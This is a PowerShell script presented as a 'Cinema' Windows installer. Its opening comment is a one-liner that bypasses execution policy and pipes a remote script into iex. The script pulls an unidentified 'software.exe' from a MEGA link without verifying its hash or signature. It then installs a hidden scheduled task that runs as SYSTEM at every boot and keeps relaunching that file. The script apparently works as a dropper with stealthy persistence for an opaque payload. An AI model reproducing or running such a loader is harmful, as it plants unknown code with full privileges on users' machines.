
# Set-ExecutionPolicy Bypass -Scope Process -Force; irm "https://raw.githubusercontent.com/Mahaboob929/cinema/main/setup_cinema.ps1" | iex

# ==========================================
# CINEMA AUTOMATED WINDOWS INSTALLER
# MEGA DOWNLOAD + POWERSHELL WATCHDOG
# No third-party service manager
# ==========================================

$ErrorActionPreference = "Stop"

# 1. CONFIGURATION
$InstallDir = "C:\Services\CinemaService"
$DownloadUrl = "https://mega.nz/file/D3wElbaI#1BfSrDKeh7WZ7XwMNkZwkv61UYZrNRIxbEwV2Ww5M7M"

$TargetExeName = "software.exe"
$OutputFile = Join-Path $InstallDir $TargetExeName

$WatchdogFile = Join-Path $InstallDir "watchdog.ps1"
$WatchdogLog = Join-Path $InstallDir "watchdog.log"

$TaskName = "Cinema Background Watchdog"

$MegaInstaller = "$env:TEMP\MEGAcmdSetup64.exe"
$MegaInstallerUrl = "https://mega.nz/MEGAcmdSetup64.exe"

# 2. ADMINISTRATOR CHECK
$IsAdmin = ([Security.Principal.WindowsPrincipal] `
    [Security.Principal.WindowsIdentity]::GetCurrent()
).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)

if (!$IsAdmin) {
    throw "Please run PowerShell as Administrator."
}

# 3. CREATE INSTALLATION DIRECTORY
Write-Host "[1/7] Preparing installation directory..."

New-Item -Path $InstallDir -ItemType Directory -Force |
    Out-Null

# 4. INSTALL MEGACMD
Write-Host "[2/7] Checking MEGAcmd..."

$MegaPath = "$env:LOCALAPPDATA\MEGAcmd"
$MegaGet = Join-Path $MegaPath "mega-get.bat"

if (!(Test-Path $MegaGet)) {

    Write-Host "Downloading MEGAcmd installer..."

    Invoke-WebRequest `
        -Uri $MegaInstallerUrl `
        -OutFile $MegaInstaller

    if (!(Test-Path $MegaInstaller) -or
        (Get-Item $MegaInstaller).Length -lt 1MB) {
        throw "MEGAcmd installer download failed."
    }

    $Signature = Get-AuthenticodeSignature $MegaInstaller

    if ($Signature.Status -ne "Valid") {
        throw "MEGAcmd installer signature is invalid."
    }

    Write-Host "Installing MEGAcmd..."

    $Process = Start-Process `
        -FilePath $MegaInstaller `
        -ArgumentList "/S" `
        -Wait `
        -PassThru

    if ($Process.ExitCode -ne 0) {
        throw "MEGAcmd installation failed."
    }

    if (!(Test-Path $MegaGet)) {
        throw "MEGAcmd command not found."
    }
}

# 5. START MEGACMD SERVER
Write-Host "[3/7] Starting MEGAcmd server..."

$env:PATH += ";$MegaPath"

$MegaServer = Join-Path $MegaPath "MEGAcmdServer.exe"

if (Test-Path $MegaServer) {

    $Running = Get-Process -Name "MEGAcmdServer" `
        -ErrorAction SilentlyContinue

    if (!$Running) {
        Start-Process -FilePath $MegaServer
        Start-Sleep -Seconds 5
    }
}

# 6. DOWNLOAD APPLICATION
Write-Host "[4/7] Downloading Cinema application..."

if (Test-Path $OutputFile) {
    Remove-Item $OutputFile -Force
}

& $MegaGet $DownloadUrl $OutputFile

if ($LASTEXITCODE -ne 0) {
    throw "MEGA download failed."
}

if (!(Test-Path $OutputFile)) {
    throw "Application download failed."
}

$FileInfo = Get-Item $OutputFile

if ($FileInfo.Length -lt 100KB) {
    throw "Downloaded executable is too small."
}

# Validate PE executable
$Bytes = [System.IO.File]::ReadAllBytes($OutputFile)

if ($Bytes.Length -lt 256 -or
    $Bytes[0] -ne 0x4D -or
    $Bytes[1] -ne 0x5A) {
    throw "Downloaded file is not a valid Windows executable."
}

$PEOffset = [BitConverter]::ToInt32($Bytes, 0x3C)

if ($PEOffset -lt 0 -or
    $PEOffset + 4 -gt $Bytes.Length -or
    $Bytes[$PEOffset] -ne 0x50 -or
    $Bytes[$PEOffset + 1] -ne 0x45 -or
    $Bytes[$PEOffset + 2] -ne 0x00 -or
    $Bytes[$PEOffset + 3] -ne 0x00) {
    throw "Invalid PE executable structure."
}

Write-Host "Application downloaded successfully."
Write-Host "File size: $([math]::Round($FileInfo.Length / 1MB, 2)) MB"

# 7. REMOVE OLD CINEMA SERVICE
Write-Host "[5/7] Removing previous Cinema service..."

$ExistingService = Get-Service -Name "cinema" `
    -ErrorAction SilentlyContinue

if ($ExistingService) {

    if ($ExistingService.Status -ne "Stopped") {
        Stop-Service -Name "cinema" -Force

        (Get-Service "cinema").WaitForStatus(
            "Stopped",
            [TimeSpan]::FromSeconds(30)
        )
    }

    sc.exe delete cinema | Out-Null

    Start-Sleep -Seconds 2
}

# 8. CREATE WATCHDOG SCRIPT
Write-Host "[6/7] Creating Cinema watchdog..."

$WatchdogScript = @'
$ErrorActionPreference = "Stop"

$Exe = "C:\Services\CinemaService\software.exe"
$AppDir = "C:\Services\CinemaService"
$Log = "C:\Services\CinemaService\watchdog.log"

function Write-Log {
    param([string]$Message)

    Add-Content -Path $Log -Value (
        "$(Get-Date -Format 'yyyy-MM-dd HH:mm:ss') - $Message"
    )
}

Write-Log "Cinema watchdog started."

# Exit immediately if application is missing
if (!(Test-Path -LiteralPath $Exe -PathType Leaf)) {
    Write-Log "FATAL: software.exe is missing. Watchdog exiting."
    exit 1
}

# Verify application remains present during monitoring
while ($true) {

    if (!(Test-Path -LiteralPath $Exe -PathType Leaf)) {
        Write-Log "FATAL: software.exe was deleted. Watchdog exiting."
        exit 1
    }

    try {

        # Find only the application at our installation path
        $RunningProcess = Get-CimInstance Win32_Process `
            -Filter "Name='software.exe'" `
            -ErrorAction Stop |
            Where-Object {
                $_.ExecutablePath -ieq $Exe
            } |
            Select-Object -First 1

        if (!$RunningProcess) {

            Write-Log "Application not running. Starting Cinema..."

            $Started = Start-Process `
                -FilePath $Exe `
                -WorkingDirectory $AppDir `
                -PassThru `
                -ErrorAction Stop

            Write-Log "Application launched. PID: $($Started.Id)"

            # Allow application time to initialize
            Start-Sleep -Seconds 10

            # Check whether it survived startup
            $CheckProcess = Get-CimInstance Win32_Process `
                -Filter "Name='software.exe'" `
                -ErrorAction Stop |
                Where-Object {
                    $_.ExecutablePath -ieq $Exe
                }

            if (!$CheckProcess) {
                Write-Log "Application exited during startup."
            }
        }

    }
    catch {
        Write-Log "ERROR: $($_.Exception.Message)"
    }

    # Check every 5 seconds
    Start-Sleep -Seconds 5
}
'@

Set-Content -Path $WatchdogFile `
    -Value $WatchdogScript `
    -Encoding UTF8

# 9. REGISTER WINDOWS TASK
Write-Host "[7/7] Registering automatic background watchdog..."

# Remove previous watchdog task
Unregister-ScheduledTask `
    -TaskName $TaskName `
    -Confirm:$false `
    -ErrorAction SilentlyContinue

$PowerShellExe = Join-Path $env:SystemRoot `
    "System32\WindowsPowerShell\v1.0\powershell.exe"

$Action = New-ScheduledTaskAction `
    -Execute $PowerShellExe `
    -Argument "-NoProfile -NonInteractive -ExecutionPolicy Bypass -WindowStyle Hidden -File `"$WatchdogFile`"" `
    -WorkingDirectory $InstallDir

$Trigger = New-ScheduledTaskTrigger -AtStartup

$Principal = New-ScheduledTaskPrincipal `
    -UserId "SYSTEM" `
    -LogonType ServiceAccount `
    -RunLevel Highest

$Settings = New-ScheduledTaskSettingsSet `
    -ExecutionTimeLimit ([TimeSpan]::Zero) `
    -RestartCount 999 `
    -RestartInterval (New-TimeSpan -Minutes 1) `
    -MultipleInstances IgnoreNew

Register-ScheduledTask `
    -TaskName $TaskName `
    -Action $Action `
    -Trigger $Trigger `
    -Principal $Principal `
    -Settings $Settings `
    -Description "Monitors and maintains Cinema background application." `
    -Force | Out-Null

# Start watchdog immediately
Start-ScheduledTask -TaskName $TaskName

Start-Sleep -Seconds 3

# 10. FINAL STATUS
Write-Host ""
Write-Host "=========================================="
Write-Host " CINEMA INSTALLATION COMPLETED"
Write-Host "=========================================="

Get-ScheduledTask -TaskName $TaskName |
    Select-Object TaskName, State

Write-Host ""
Write-Host "Application : $OutputFile"
Write-Host "Watchdog    : $WatchdogFile"
Write-Host "Log         : $WatchdogLog"
Write-Host "Startup     : Windows boot"
Write-Host "Monitoring  : Every 5 seconds"
Write-Host "Recovery    : Automatic process restart"
Write-Host ""
Write-Host "Cinema watchdog installation complete."
